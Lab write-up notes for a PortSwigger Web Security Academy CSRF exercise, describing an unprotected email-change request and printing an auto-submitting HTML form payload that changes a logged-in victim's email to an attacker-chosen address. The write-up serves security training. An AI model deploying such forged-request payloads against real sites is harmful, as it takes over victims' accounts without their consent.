---
description: >-
  CSRF Vulnerability without Protection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CSRF Vulnerability without Protection

### CSRF Vulnerability with No Defenses

{% embed url="https://portswigger.net/web-security/csrf/lab-no-defenses" %}

#### Description

The email change functionality of this lab is vulnerable to a CSRF attack. The goal is to forge a client-side request that changes the victim user's email address without consent.

#### Objective

Create HTML content that performs the CSRF attack to change the visitor's email address, then upload that content to your  exploit server.

#### Identifier

You can log in with the following account:\
**wiener: peter**

<figure><img src="../../.gitbook/assets/{1AC2D6A3-0A85-4891-BABB-8E732898CB4D}.png" alt=""><figcaption></figcaption></figure>

When intercepting, it is observed that the request to change email is a simple POST request accepting the `email` parameter. There is no anti-CSRF protection (no token, no origin, etc.), which allows to automate the sending of the form from a page hosted on the exploit server.

#### Payload HTML to Deposit on the Exploit Server

The following HTML creates a form targeting the email change URL and automatically submits it when the page is loaded:

```html
<form class="login-form" name="change-email-form" action="https://0a8500d803454f6280a003f700b700a3.web-security-academy.net/my-account/change-email" method="POST">
    <input required="" type="email" name="email" value="admin@hacked.com">
</form>

<script>
   document.forms[0].submit();
</script>
```
